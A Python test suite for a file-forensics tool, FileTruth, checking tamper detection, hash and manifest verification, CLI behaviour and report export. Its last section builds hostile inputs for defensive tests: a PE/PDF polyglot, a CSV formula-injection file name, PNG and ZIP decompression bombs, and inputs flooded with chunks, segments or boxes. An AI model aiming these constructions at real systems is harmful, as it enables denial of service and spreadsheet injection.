import hashlib
import json
import os
import shutil
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
SAMPLES = os.path.join(ROOT, "samples")
sys.path.insert(0, ROOT)
os.environ["FILETRUTH_LANG"] = "zh"

from filetruth.engine import analyze_file, compare_files, compare_with_hash  # noqa: E402

PY = sys.executable
passed = 0
failed = 0


def check(cond, name, extra=""):
    global passed, failed
    if cond:
        passed += 1
        print("  PASS", name)
    else:
        failed += 1
        print("  FAIL", name, extra)


def titles(rep):
    return " | ".join(f.title for f in rep.findings)


def main():
    print("== 结构检测用例 ==")
    cases = [
        ("clean.png", "clean", None),
        ("clean.jpg", "clean", None),
        ("clean.pdf", "clean", None),
        ("normal.docx", "clean", None),
        ("notes.txt", "clean", None),
        ("archive.zip", "clean", None),
        ("ai.png", "warn", "AI"),
        ("appended.png", "warn", "附加"),
        ("appended.jpg", "warn", "附加"),
        ("edited.jpg", "warn", "编辑软件"),
        ("updated.pdf", "warn", "增量"),
        ("updated.pdf", "warn", "JavaScript"),
        ("macro.docx", "warn", "宏"),
        ("archive_trailing.zip", "warn", "附加"),
        ("tampered.exe", "warn", "校验和"),
        ("badcrc.png", "danger", "CRC"),
        ("truncated.jpg", "danger", "JPEG"),
        ("fake.jpg", "danger", "不符"),
        ("thumb_ok.jpg", "clean", "缩略图与主图内容一致"),
        ("thumb_bad.jpg", "warn", "缩略图与主图内容明显不一致"),
        ("splice_screenshot.jpg", "warn", "局部区域压缩特征与全图不一致"),
        ("splice_screenshot.png", "warn", "局部区域纹理"),
        ("video_ok.mp4", "clean", "已做流媒体优化"),
        ("video_edited.mp4", "warn", "时间倒挂"),
        ("video_truncated.mp4", "danger", "mdat"),
        ("audio_ok.mp3", "clean", None),
        ("audio_bad.mp3", "danger", "ID3v2 标签被截断"),
    ]
    has_win_exe = os.path.exists(os.path.join(SAMPLES, "signed.exe"))
    if has_win_exe:
        cases.append(("signed.exe", "clean", None))
    else:
        cases.append(("mini.exe", "clean", None))
        cases.append(("packed.exe", "warn", "加壳"))
    cache = {}
    for name, verdict, kw in cases:
        if name not in cache:
            cache[name] = analyze_file(os.path.join(SAMPLES, name))
        rep = cache[name]
        cond = rep.verdict == verdict and (kw is None or kw in titles(rep))
        check(cond, f"{name} -> {verdict}" + (f" ({kw})" if kw else ""), f"got {rep.verdict} / {titles(rep)}")

    print("== 截图与视频/音频取证用例 ==")
    from filetruth import screenshot_check, video_check
    rep_sj = cache["splice_screenshot.jpg"]
    check(any(k == "压缩一致性扫描" for k, _ in rep_sj.facts), "JPEG 截图写入压缩一致性扫描事实", str(rep_sj.facts))
    check(any("8x8" in f.detail and "不是绝对鉴定" in f.detail or "并非绝对鉴定" in f.detail or "属于线索" in f.detail for f in rep_sj.findings), "截图告警带线索说明", titles(rep_sj))
    rep_sp = cache["splice_screenshot.png"]
    check(any(k == "局部纹理一致性扫描" for k, _ in rep_sp.facts), "PNG 截图写入纹理一致性扫描事实")
    heat_path = os.path.join(SAMPLES, "_tmp_heat.png")
    stats = screenshot_check.render_heatmap(os.path.join(SAMPLES, "splice_screenshot.jpg"), heat_path)
    heat_ok = False
    warm = 0
    if os.path.isfile(heat_path) and os.path.getsize(heat_path) > 1000:
        from PIL import Image
        him = Image.open(heat_path).convert("RGB")
        getter = getattr(him, "get_flattened_data", him.getdata)
        for r, g, b in getter():
            if r > 170 and r > g + 40 and r > b + 40:
                warm += 1
        heat_ok = him.size[0] >= 400 and warm > 100
    check(heat_ok and len(stats.get("regions") or []) >= 1, "热力图 PNG 可生成且含暖色高亮区域", f"warm={warm} stats={ {k: stats.get(k) for k in ('grid_w','grid_h','width','height')} }")
    rep_vo = cache["video_ok.mp4"]
    check(any(k == "容器品牌 (ftyp)" and "isom" in v for k, v in rep_vo.facts), "MP4 ftyp 品牌写入事实", str(rep_vo.facts))
    check(any(k == "编码器标签 (©too)" and "TestEncoder 1.0" in v for k, v in rep_vo.facts), "MP4 ©too 编码器标签写入事实")
    check(any(k == "视频尺寸" and "640 x 360" in v for k, v in rep_vo.facts), "MP4 视频尺寸解析")
    rep_ve = cache["video_edited.mp4"]
    check("末尾附加" in titles(rep_ve) and "时间倒挂" in titles(rep_ve) and "编辑列表" in titles(rep_ve), "MP4 末尾附加/时间倒挂/编辑列表均检出", titles(rep_ve))
    check(any(k == "GPS 位置" and "+22.5431" in v for k, v in rep_ve.facts), "MP4 GPS 位置解析", str(rep_ve.facts))
    check("moov 位于 mdat 之后" in titles(rep_ve), "MP4 moov 后置（未流媒体优化）提示", titles(rep_ve))
    rep_ao = cache["audio_ok.mp3"]
    check(any(k == "音频参数" and "128 kbps" in v and "44100 Hz" in v and "Layer III" in v for k, v in rep_ao.facts), "MP3 音频参数解析正确（含 44100 Hz）", str(rep_ao.facts))
    check(any(k == "编码软件标签 (TSSE)" and "LAME" in v for k, v in rep_ao.facts), "MP3 TSSE 编码软件标签解析")
    check(any(k == "ID3v1 标签" for k, _ in rep_ao.facts), "MP3 ID3v1 标签识别")
    rep_ab = cache["audio_bad.mp3"]
    check(any("标签被截断" in f.title for f in rep_ab.findings), "MP3 ID3v2 截断 -> danger", titles(rep_ab))

    print("== 哈希核对用例 ==")
    rep = analyze_file(os.path.join(SAMPLES, "clean.png"))
    sha = rep.hashes["sha256"]
    check(compare_with_hash(rep, sha)[0] == "ok", "sha256 一致")
    check(compare_with_hash(rep, "  " + sha.upper() + " \n")[0] == "ok", "大写/空白容错")
    check(compare_with_hash(rep, "sha256:" + sha)[0] == "ok", "带前缀容错")
    check(compare_with_hash(rep, "0" * 64)[0] == "danger", "sha256 不一致 -> danger")
    check(compare_with_hash(rep, rep.hashes["md5"])[0] == "ok", "md5 自动识别")
    check(compare_with_hash(rep, "abc")[0] == "warn", "长度错误 -> warn")
    check(compare_with_hash(rep, "z" * 64)[0] == "warn", "非法字符 -> warn")

    print("== 文件比对用例 ==")
    tmp = os.path.join(SAMPLES, "_tmp_compare.bin")
    src = os.path.join(SAMPLES, "clean.png")
    shutil.copyfile(src, tmp)
    res = compare_files(src, tmp)
    check(res["same"] is True, "相同文件比对")
    data = bytearray(open(src, "rb").read())
    data[100] ^= 0xFF
    with open(tmp, "wb") as f:
        f.write(bytes(data))
    res = compare_files(src, tmp)
    check(res["same"] is False and res["first_diff"] == 100 and res["diff_bytes"] == 1,
          "单字节差异定位", str(res))
    data = open(src, "rb").read()
    with open(tmp, "wb") as f:
        f.write(data + b"tail")
    res = compare_files(src, tmp)
    check(res["same"] is False and res["first_diff"] == len(data), "尾部追加差异定位", str(res))
    os.remove(tmp)

    print("== 图片取证（量化表 / EXIF 缩略图）==")
    rep = analyze_file(os.path.join(SAMPLES, "clean.jpg"))
    check(any("量化表指纹" in k and "Q≈90" in v for k, v in rep.facts), "JPEG 量化表指纹估算 Q≈90", str(rep.facts))
    check(any("标准 libjpeg" in v for k, v in rep.facts if "量化表" in k), "Pillow JPEG 表识别为标准 libjpeg 表")
    rep_ok = analyze_file(os.path.join(SAMPLES, "thumb_ok.jpg"))
    check(rep_ok.verdict == "clean" and "缩略图与主图内容一致" in titles(rep_ok), "缩略图与主图一致 -> ok", f"{rep_ok.verdict} / {titles(rep_ok)}")
    check(any(k == "EXIF 缩略图" for k, _ in rep_ok.facts), "EXIF 缩略图尺寸写入事实")
    check("量化表不同" in titles(rep_ok), "缩略图与主图量化表不同给出提示")
    rep_bad = analyze_file(os.path.join(SAMPLES, "thumb_bad.jpg"))
    check(rep_bad.verdict == "warn" and "缩略图与主图内容明显不一致" in titles(rep_bad), "缩略图与主图不一致 -> warn", f"{rep_bad.verdict} / {titles(rep_bad)}")

    print("== 批量扫描 / 清单核对 / 报告导出 ==")
    from filetruth import batch
    files = batch.collect_files([SAMPLES])
    check(len(files) >= 18 and all(os.path.isfile(p) for p in files), "collect_files 递归收集样本", str(len(files)))

    tmpdir = os.path.join(SAMPLES, "_tmp_batch")
    shutil.rmtree(tmpdir, ignore_errors=True)
    os.makedirs(os.path.join(tmpdir, "sub"))
    os.makedirs(os.path.join(tmpdir, ".venv"))
    shutil.copyfile(os.path.join(SAMPLES, "clean.png"), os.path.join(tmpdir, "a.png"))
    shutil.copyfile(os.path.join(SAMPLES, "notes.txt"), os.path.join(tmpdir, "sub", "b.txt"))
    shutil.copyfile(os.path.join(SAMPLES, "fake.jpg"), os.path.join(tmpdir, ".venv", "skip.bin"))
    collected = batch.collect_files([tmpdir])
    rel = sorted(os.path.relpath(p, tmpdir).replace("\\", "/") for p in collected)
    check(rel == ["a.png", "sub/b.txt"], "collect_files 递归并跳过 .venv 等目录", str(rel))

    def sha256_file(p):
        h = hashlib.sha256()
        with open(p, "rb") as f:
            h.update(f.read())
        return h.hexdigest()

    sha_a = sha256_file(os.path.join(tmpdir, "a.png"))
    sha_b = sha256_file(os.path.join(tmpdir, "sub", "b.txt"))
    good_manifest = os.path.join(tmpdir, "SHA256SUMS.txt")
    with open(good_manifest, "w", encoding="utf-8") as f:
        f.write(f"{sha_a} *a.png\n\n# comment line\n{sha_b}  sub/b.txt\n")
    res = batch.verify_manifest(good_manifest)
    check(res["summary"]["ok"] == 2 and res["summary"]["mismatch"] == 0 and res["summary"]["missing"] == 0,
          "sha256sum 格式清单全部一致", str(res["summary"]))

    bad_manifest = os.path.join(tmpdir, "sums_bad.txt")
    with open(bad_manifest, "w", encoding="utf-8") as f:
        f.write(f"{'0' * 64}  a.png\n{sha_b}  sub/b.txt\n{sha_a}  missing.bin\n")
    res = batch.verify_manifest(bad_manifest)
    check(res["summary"]["mismatch"] == 1 and res["summary"]["missing"] == 1 and res["summary"]["ok"] == 1,
          "清单不一致 / 缺失分别统计", str(res["summary"]))

    ps_manifest = os.path.join(tmpdir, "ps_hashes.txt")
    with open(ps_manifest, "w", encoding="utf-8") as f:
        f.write(f"Algorithm : SHA256\nHash      : {sha_a.upper()}\nPath      : {os.path.join(tmpdir, 'a.png')}\n\n")
        f.write("Algorithm       Hash                                                             Path\n")
        f.write("---------       ----                                                             ----\n")
        f.write(f"SHA256          {sha_b}  sub/b.txt\n")
    res = batch.verify_manifest(ps_manifest)
    check(res["summary"]["ok"] == 2 and res["summary"].get("bad_format", 0) == 0, "PowerShell Get-FileHash 文本格式清单可解析", str(res["summary"]))

    tag_manifest = os.path.join(tmpdir, "gnu_tag_manifest.txt")
    with open(tag_manifest, "w", encoding="utf-8") as f:
        f.write(f"SHA256 (a.png) = {sha_a}\nSHA256(sub/b.txt) = {sha_b}\n")
    res = batch.verify_manifest(tag_manifest)
    check(res["summary"]["ok"] == 2, "GNU --tag / BSD 带空格格式清单可解析", str(res["summary"]))

    bom_manifest = os.path.join(tmpdir, "utf8_bom_manifest.txt")
    with open(bom_manifest, "wb") as f:
        f.write(b"\xef\xbb\xbf" + f"{sha_a}  a.png\n{sha_b}  sub/b.txt\n".encode("utf-8"))
    res = batch.verify_manifest(bom_manifest)
    check(res["summary"]["ok"] == 2, "UTF-8 BOM 清单第一条不被丢弃", str(res["summary"]))

    utf16_manifest = os.path.join(tmpdir, "utf16le_manifest.txt")
    ps_text = f"Algorithm : SHA256\nHash      : {sha_a.upper()}\nPath      : a.png\n\nSHA256          {sha_b}  sub/b.txt\n"
    with open(utf16_manifest, "wb") as f:
        f.write(b"\xff\xfe" + ps_text.encode("utf-16-le"))
    res = batch.verify_manifest(utf16_manifest)
    check(res["summary"]["ok"] == 2, "UTF-16 LE（PowerShell 5.1 重定向）清单可解析", str(res["summary"]))

    malformed_manifest = os.path.join(tmpdir, "malformed_manifest.txt")
    with open(malformed_manifest, "w", encoding="utf-8") as f:
        f.write(f"{sha_a}  a.png\nnot-hex-hash  sub/b.txt\n")
    res = batch.verify_manifest(malformed_manifest)
    check(res["summary"]["ok"] == 1 and res["summary"]["bad_format"] == 1
          and any(e["status"] == "bad_format" for e in res["entries"]),
          "文本清单部分畸形行计入格式错误而不是静默跳过", str(res["summary"]))
    malformed_csv = os.path.join(tmpdir, "malformed_manifest.csv")
    with open(malformed_csv, "w", encoding="utf-8", newline="") as f:
        f.write(f"path,sha256\na.png,{sha_a}\nsub/b.txt,\n")
    res = batch.verify_manifest(malformed_csv, base_dir=tmpdir)
    check(res["summary"]["ok"] == 1 and res["summary"]["bad_format"] == 1
          and any(e["status"] == "bad_format" and e["name"] == "sub/b.txt" for e in res["entries"]),
          "CSV 清单无哈希行计入格式错误而不是静默跳过", str(res["summary"]))
    _verify_env = dict(os.environ)
    _verify_env["PYTHONIOENCODING"] = "utf-8"
    cp = subprocess.run([PY, "-m", "filetruth", "--verify", malformed_csv, "--base", tmpdir],
                        cwd=ROOT, capture_output=True, env=_verify_env, timeout=120)
    check(cp.returncode == 2 and "格式错误 1" in cp.stdout.decode("utf-8", "replace"),
          "CLI --verify 存在畸形条目时返回 rc 2 并在汇总显示格式错误", f"rc={cp.returncode} out={cp.stdout[:300]!r}")

    empty_manifest = os.path.join(tmpdir, "empty_manifest.txt")
    with open(empty_manifest, "w", encoding="utf-8") as f:
        f.write("# only comments\n\nnot a hash line\n")
    empty_raised = False
    try:
        batch.verify_manifest(empty_manifest)
    except ValueError as e:
        empty_raised = "没有可识别" in str(e)
    check(empty_raised, "清单解析到 0 条时报错而不是静默通过")

    scandir = os.path.join(tmpdir, "scandir")
    os.makedirs(os.path.join(scandir, "inner"))
    shutil.copyfile(os.path.join(SAMPLES, "clean.png"), os.path.join(scandir, "one.png"))
    shutil.copyfile(os.path.join(SAMPLES, "notes.txt"), os.path.join(scandir, "inner", "two.txt"))
    reps = batch.scan_paths([scandir], workers=2)
    check(len(reps) == 2 and all(r.verdict == "clean" for r in reps), "scan_paths 批量分析文件夹", str([(r.path, r.verdict) for r in reps]))

    html_path = os.path.join(tmpdir, "report.html")
    csv_path = os.path.join(tmpdir, "report.csv")
    batch.export_html(reps, html_path)
    batch.export_csv(reps, csv_path)
    with open(html_path, encoding="utf-8") as f:
        html_text = f.read()
    check("FileTruth 扫描报告" in html_text and "one.png" in html_text and "<details" in html_text, "HTML 报告导出内容完整")
    with open(csv_path, encoding="utf-8-sig") as f:
        csv_text = f.read()
    check("文件名,路径,大小(字节),类型,结论" in csv_text and "one.png" in csv_text and "two.txt" in csv_text, "CSV 报告导出内容完整")

    print("== 命令行用例 ==")
    env = dict(os.environ)
    env["PYTHONIOENCODING"] = "utf-8"

    def run(*args):
        return subprocess.run([PY, "-m", "filetruth", *args], cwd=ROOT, capture_output=True, env=env, timeout=120)

    cp = run(os.path.join("samples", "clean.png"))
    check(cp.returncode == 0, "CLI clean -> rc 0", f"rc={cp.returncode} err={cp.stderr[:300]!r}")
    check("未见明显篡改痕迹" in cp.stdout.decode("utf-8", "replace"), "CLI 文本输出含结论")

    cp = run(os.path.join("samples", "updated.pdf"))
    check(cp.returncode == 1, "CLI warn -> rc 1", f"rc={cp.returncode}")

    cp = run(os.path.join("samples", "fake.jpg"))
    check(cp.returncode == 2, "CLI danger -> rc 2", f"rc={cp.returncode}")

    cp = run("--json", os.path.join("samples", "clean.pdf"))
    ok_json = False
    try:
        arr = json.loads(cp.stdout.decode("utf-8"))
        ok_json = isinstance(arr, list) and arr[0]["verdict"] == "clean" and arr[0]["hashes"]["sha256"]
    except Exception:
        pass
    check(ok_json, "CLI --json 输出可解析")

    cp = run("--expect", sha, os.path.join("samples", "clean.png"))
    check(cp.returncode == 0 and "哈希一致" in cp.stdout.decode("utf-8", "replace"), "CLI --expect 正确哈希 -> rc 0")
    cp = run("--expect", "0" * 64, os.path.join("samples", "clean.png"))
    check(cp.returncode == 2 and "哈希不一致" in cp.stdout.decode("utf-8", "replace"), "CLI --expect 错误哈希 -> rc 2")

    cp = run("--compare", os.path.join("samples", "clean.png"), os.path.join("samples", "clean.png"))
    check(cp.returncode == 0 and "完全一致" in cp.stdout.decode("utf-8", "replace"), "CLI --compare 相同 -> rc 0")
    cp = run("--compare", os.path.join("samples", "clean.png"), os.path.join("samples", "appended.png"))
    check(cp.returncode == 2 and "不一致" in cp.stdout.decode("utf-8", "replace"), "CLI --compare 不同 -> rc 2")

    cp = subprocess.run([PY, "-m", "filetruth.cli"], cwd=ROOT, capture_output=True, env=env, timeout=60)
    check(cp.returncode == 3, "CLI 无参数 -> rc 3", f"rc={cp.returncode}")
    cp = run("samples/not_exist_file.bin")
    check(cp.returncode == 3, "CLI 文件不存在 -> rc 3")

    cli_html = os.path.join(tmpdir, "cli_report.html")
    cli_csv = os.path.join(tmpdir, "cli_report.csv")
    cp = run("--html", cli_html, "--csv", cli_csv, os.path.join("samples", "clean.png"), os.path.join("samples", "clean.jpg"))
    check(cp.returncode == 0 and os.path.isfile(cli_html) and os.path.isfile(cli_csv), "CLI --html/--csv 导出", f"rc={cp.returncode} err={cp.stderr[:200]!r}")
    if os.path.isfile(cli_html):
        with open(cli_html, encoding="utf-8") as f:
            cli_html_text = f.read()
        check("clean.png" in cli_html_text and "clean.jpg" in cli_html_text, "CLI 导出 HTML 含多个文件")

    cp = run(scandir, "--json")
    ok_dir = False
    try:
        arr = json.loads(cp.stdout.decode("utf-8"))
        ok_dir = cp.returncode == 0 and len(arr) == 2 and {x["verdict"] for x in arr} == {"clean"}
    except Exception:
        pass
    check(ok_dir, "CLI 直接传文件夹递归扫描", f"rc={cp.returncode} out={cp.stdout[:200]!r} err={cp.stderr[:200]!r}")

    cp = run("--verify", good_manifest)
    check(cp.returncode == 0 and "一致 2" in cp.stdout.decode("utf-8", "replace"), "CLI --verify 清单一致 -> rc 0", f"rc={cp.returncode} out={cp.stdout[:300]!r}")
    cp = run("--verify", bad_manifest)
    check(cp.returncode == 2 and "不一致 1" in cp.stdout.decode("utf-8", "replace") and "缺失 1" in cp.stdout.decode("utf-8", "replace"), "CLI --verify 有异常 -> rc 2", f"rc={cp.returncode} out={cp.stdout[:300]!r}")
    cp = run("--verify", tag_manifest)
    check(cp.returncode == 0 and "一致 2" in cp.stdout.decode("utf-8", "replace"), "CLI --verify GNU --tag 清单 -> rc 0", f"rc={cp.returncode} out={cp.stdout[:300]!r}")
    cp = run("--verify", empty_manifest)
    check(cp.returncode == 3 and "没有可识别" in cp.stderr.decode("utf-8", "replace"), "CLI --verify 空清单 -> rc 3 并报错", f"rc={cp.returncode} err={cp.stderr[:300]!r}")

    cp = run("--context-menu", "status")
    check(cp.returncode == 0, "CLI --context-menu status 可调用", f"rc={cp.returncode} err={cp.stderr[:200]!r}")

    print("== 截图热力图 CLI 用例 ==")
    hm_cli = os.path.join(tmpdir, "cli_heat.png")
    cp = run("--heatmap", hm_cli, os.path.join("samples", "splice_screenshot.jpg"))
    check(cp.returncode == 1 and os.path.isfile(hm_cli) and "热力图已保存" in cp.stderr.decode("utf-8", "replace"),
          "CLI --heatmap 生成热力图（warn -> rc 1）", f"rc={cp.returncode} err={cp.stderr[:200]!r}")
    cp = run("--heatmap", os.path.join(tmpdir, "x.png"), os.path.join("samples", "notes.txt"))
    check(cp.returncode == 3 and "热力图仅支持" in cp.stderr.decode("utf-8", "replace"), "CLI --heatmap 非图片 -> rc 3", f"rc={cp.returncode} err={cp.stderr[:200]!r}")
    cp = run("--heatmap", os.path.join(tmpdir, "x.png"), os.path.join("samples", "clean.png"), os.path.join("samples", "clean.jpg"))
    check(cp.returncode == 3 and "单张图片" in cp.stderr.decode("utf-8", "replace"), "CLI --heatmap 多文件 -> rc 3", f"rc={cp.returncode} err={cp.stderr[:200]!r}")

    print("== 安全与健壮性对抗用例 ==")
    import csv as _csv
    import io as _io
    import struct as _struct
    import zipfile as _zipfile
    import zlib as _zlib
    from filetruth.model import Report as _Report
    from filetruth import archive_check as _arch
    # 1. PE 内嵌 %PDF- 字符串不应劫持格式判定
    pe_src = os.path.join(SAMPLES, "mini.exe" if os.path.exists(os.path.join(SAMPLES, "mini.exe")) else "signed.exe")
    with open(pe_src, "rb") as f:
        _raw = bytearray(f.read())
    _off = _struct.unpack("<I", bytes(_raw[0x3c:0x40]))[0]
    _pos = 2 if _off > 32 else max(2, _off + 24)
    _raw[_pos:_pos + 8] = b"%PDF-1.7"
    _poly = os.path.join(tmpdir, "poly.pdf")
    with open(_poly, "wb") as f:
        f.write(_raw)
    _prep = analyze_file(_poly)
    check(_prep.kind == "pe" and _prep.verdict == "danger" and any("扩展名与实际内容不符" in x.title for x in _prep.findings),
          "PE 内嵌 %PDF- 字符串不被误判为 PDF", f"kind={_prep.kind} verdict={_prep.verdict} titles={titles(_prep)}")
    # 2. CSV 公式注入前缀
    _csvp = os.path.join(tmpdir, "formula.csv")
    _frep = _Report(path="=1+1@SUM(A1).txt")
    _frep.add("ok", "ok")
    batch.export_csv([_frep], _csvp)
    with open(_csvp, encoding="utf-8-sig") as f:
        _rows = list(_csv.reader(f))
    check(len(_rows) >= 2 and _rows[1][0].startswith("'=") and _rows[1][1].startswith("'"),
          "CSV 导出对公式起始字符加单引号前缀", str(_rows[1][:2]) if len(_rows) > 1 else "no rows")
    # 3. 输出路径不得覆盖输入文件
    _self_img = os.path.join(tmpdir, "self_heat.png")
    shutil.copyfile(os.path.join(SAMPLES, "clean.png"), _self_img)
    with open(_self_img, "rb") as f:
        _before_img = f.read()
    cp = run("--heatmap", _self_img, _self_img)
    with open(_self_img, "rb") as f:
        _after_img = f.read()
    check(cp.returncode == 3 and _before_img == _after_img, "CLI --heatmap 拒绝覆盖输入图片", f"rc={cp.returncode} err={cp.stderr.decode('utf-8','replace')[:200]!r}")
    _self_txt = os.path.join(tmpdir, "self_report.txt")
    with open(_self_txt, "w", encoding="utf-8") as f:
        f.write("original content\n")
    cp = run("--html", _self_txt, _self_txt)
    with open(_self_txt, encoding="utf-8") as f:
        _after_txt = f.read()
    check(cp.returncode == 3 and _after_txt == "original content\n", "CLI --html 拒绝覆盖输入文件", f"rc={cp.returncode} err={cp.stderr.decode('utf-8','replace')[:200]!r}")
    cp = run("--csv", _self_txt, _self_txt)
    with open(_self_txt, encoding="utf-8") as f:
        _after_txt2 = f.read()
    check(cp.returncode == 3 and _after_txt2 == "original content\n", "CLI --csv 拒绝覆盖输入文件", f"rc={cp.returncode} err={cp.stderr.decode('utf-8','replace')[:200]!r}")
    # 4. PNG zTXt 解压炸弹限制
    from PIL import Image as _TImage
    _buf = _io.BytesIO()
    _TImage.new("RGB", (4, 4), (200, 200, 200)).save(_buf, "PNG")
    _base_png = _buf.getvalue()
    _zpayload = b"Comment\x00\x00" + _zlib.compress(b"A" * (4 * 1024 * 1024))
    _zchunk = _struct.pack(">I", len(_zpayload)) + b"zTXt" + _zpayload + _struct.pack(">I", _zlib.crc32(b"zTXt" + _zpayload) & 0xFFFFFFFF)
    _bombp = os.path.join(tmpdir, "ztxt_bomb.png")
    with open(_bombp, "wb") as f:
        f.write(_base_png[:-12] + _zchunk + _base_png[-12:])
    _bprep = analyze_file(_bombp)
    check(any("PNG 文本块体积过大，已跳过" in x.title for x in _bprep.findings),
          "PNG zTXt 解压炸弹被限制并提示跳过", f"verdict={_bprep.verdict} titles={titles(_bprep)}")
    # 5. ZIP 高压缩比跳过全量 CRC 校验
    _zb = os.path.join(tmpdir, "bomb.zip")
    with _zipfile.ZipFile(_zb, "w", _zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("zeros.bin", b"\x00" * (60 * 1024 * 1024))
    _zrep = analyze_file(_zb)
    check(_zrep.verdict == "warn" and any("压缩炸弹" in x.title for x in _zrep.findings)
          and any("已跳过全量 CRC 校验" in x.title for x in _zrep.findings),
          "ZIP 高压缩比被识别并跳过全量 CRC 校验", f"verdict={_zrep.verdict} titles={titles(_zrep)}")
    # 6. 大文件场景下 ZIP 通过路径读取而非只看 400MB 前缀
    _zp = os.path.join(tmpdir, "normal.zip")
    with _zipfile.ZipFile(_zp, "w", _zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("a.bin", os.urandom(4096))
    with open(_zp, "rb") as f:
        _zdata = f.read()
    _zrep2 = _Report(path=_zp)
    _arch.analyze_zip(_zrep2, _zp, _zdata[:len(_zdata) // 2], "zip")
    check(_zrep2.verdict == "clean" and not any("结构损坏" in x.title for x in _zrep2.findings),
          "ZIP 读取使用完整文件路径，不被截断前缀误报损坏", f"verdict={_zrep2.verdict} titles={titles(_zrep2)}")
    # 7. Office 成员有限读取
    _zdoc = os.path.join(tmpdir, "big_rels.docx")
    with _zipfile.ZipFile(_zdoc, "w", _zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        zf.writestr("_rels/.rels", "A" * (5 * 1024 * 1024))
        zf.writestr("word/document.xml", "<w:document/>")
    _drep = analyze_file(_zdoc)
    check(any("压缩包内部分条目过大，已跳过读取" in x.title for x in _drep.findings),
          "Office 压缩包超大成员被有限读取跳过", f"verdict={_drep.verdict} titles={titles(_drep)}")
    # 8. PDF 重复 stream 关键字不应触发平方级耗时
    import time as _time
    _pdfp = os.path.join(tmpdir, "streams.pdf")
    with open(_pdfp, "wb") as f:
        f.write(b"%PDF-1.7\n" + b"stream\n" * 50000 + b"%%EOF")
    _t0 = _time.time()
    _prep2 = analyze_file(_pdfp)
    _pdf_dt = _time.time() - _t0
    check(_prep2.kind == "pdf" and _pdf_dt < 8.0, "PDF 重复 stream 关键字保持线性耗时", f"kind={_prep2.kind} dt={_pdf_dt:.2f}s")
    # 9. MP4 海量极小 box 限制
    _mp4p = os.path.join(tmpdir, "many_boxes.mp4")
    with open(_mp4p, "wb") as f:
        f.write(b"\x00\x00\x00\x10ftypisom\x00\x00\x00\x00" + b"\x00\x00\x00\x08free" * 600000)
    _t0 = _time.time()
    _mrep = analyze_file(_mp4p)
    _mp4_dt = _time.time() - _t0
    check(any("MP4 盒数量过多，仅解析前一部分" in x.title for x in _mrep.findings) and _mp4_dt < 8.0,
          "MP4 海量极小 box 被限制解析数量", f"dt={_mp4_dt:.2f}s titles={titles(_mrep)}")
    # 10. PNG 海量数据块限制
    _chunk = b"\x00\x00\x00\x00tEXt\x00\x00\x00\x00"
    _many_png = os.path.join(tmpdir, "many_chunks.png")
    with open(_many_png, "wb") as f:
        f.write(_base_png[:-12] + _chunk * 120000 + _base_png[-12:])
    _t0 = _time.time()
    _pcrep = analyze_file(_many_png)
    _png_dt = _time.time() - _t0
    check(any("PNG 数据块数量过多，已跳过后续部分" in x.title for x in _pcrep.findings) and _png_dt < 8.0,
          "PNG 海量数据块被限制解析数量", f"dt={_png_dt:.2f}s titles={titles(_pcrep)}")
    # 10b. PNG 块数到上限后不得误报全部通过，且仍要检测 IEND 之后的附加数据
    _valid_text_chunk = b"\x00\x00\x00\x00tEXt" + _struct.pack(">I", _zlib.crc32(b"tEXt") & 0xFFFFFFFF)
    _limit_png = os.path.join(tmpdir, "limit_tail.png")
    with open(_limit_png, "wb") as f:
        f.write(_base_png[:-12] + _valid_text_chunk * 99998 + _base_png[-12:] + b"MZ_FakeExecutable" + b"X" * 50)
    _limrep = analyze_file(_limit_png)
    _lim_titles = titles(_limrep)
    check(_limrep.verdict == "warn" and "PNG 末尾附加了" in _lim_titles and "全部数据块 CRC 校验通过" not in _lim_titles,
          "PNG 块数达上限后不误报 CRC 全部通过且仍检出 IEND 后附加数据",
          f"verdict={_limrep.verdict} titles={_lim_titles}")
    # 11. JPEG 海量微小段限制
    _many_jpg = os.path.join(tmpdir, "many_segs.jpg")
    with open(_many_jpg, "wb") as f:
        f.write(b"\xff\xd8" + b"\xff\xe1\x00\x02" * 30000 + b"\xff\xd9")
    _t0 = _time.time()
    _jrep = analyze_file(_many_jpg)
    _jpg_dt = _time.time() - _t0
    check(any("JPEG 段数量过多，仅解析前一部分" in x.title for x in _jrep.findings) and _jpg_dt < 8.0,
          "JPEG 海量微小段被限制解析数量", f"dt={_jpg_dt:.2f}s titles={titles(_jrep)}")
    # 11c. MP3 ID3v2 海量帧限制
    _id3body = (b"TIT2" + _struct.pack(">I", 1) + b"\x00\x00A") * 10000
    _id3size = len(_id3body)
    _id3ss = bytes([(_id3size >> 21) & 0x7F, (_id3size >> 14) & 0x7F, (_id3size >> 7) & 0x7F, _id3size & 0x7F])
    _id3p = os.path.join(tmpdir, "many_frames.mp3")
    with open(_id3p, "wb") as f:
        f.write(b"ID3\x03\x00\x00" + _id3ss + _id3body + b"\xff\xfb\x90\x00" + b"\x00" * 512)
    _t0 = _time.time()
    _id3rep = analyze_file(_id3p)
    _id3_dt = _time.time() - _t0
    check(_id3rep.kind == "mp3" and any("ID3v2 标签帧数量过多，仅解析前一部分" in x.title for x in _id3rep.findings) and _id3_dt < 8.0,
          "MP3 ID3v2 海量标签帧被限制解析", f"dt={_id3_dt:.2f}s titles={titles(_id3rep)}")
    # 11b. MP4 前置 free box 不应绕过容器检测
    with open(os.path.join(SAMPLES, "video_edited.mp4"), "rb") as f:
        _vdata = f.read()
    _wrap_mp4 = os.path.join(tmpdir, "wrapped_free.mp4")
    with open(_wrap_mp4, "wb") as f:
        f.write(b"\x00\x00\x00\x08free" + _vdata)
    _wrep = analyze_file(_wrap_mp4)
    check(_wrep.kind == "mp4" and _wrep.verdict == "warn" and "时间倒挂" in titles(_wrep),
          "MP4 前置 free box 仍能识别并检测", f"kind={_wrep.kind} verdict={_wrep.verdict} titles={titles(_wrep)}")
    # 11d. MP4 前置超过 64 个 free box 仍能识别
    _free64 = os.path.join(tmpdir, "free64.mp4")
    with open(_free64, "wb") as f:
        f.write(b"\x00\x00\x00\x08free" * 64 + b"\x00\x00\x00\x10ftypisom\x00\x00\x00\x00")
    _f64rep = analyze_file(_free64)
    check(_f64rep.kind == "mp4" and "缺少 moov 盒" in titles(_f64rep),
          "MP4 前置 64 个 free box 仍能识别为 MP4", f"kind={_f64rep.kind} titles={titles(_f64rep)}")
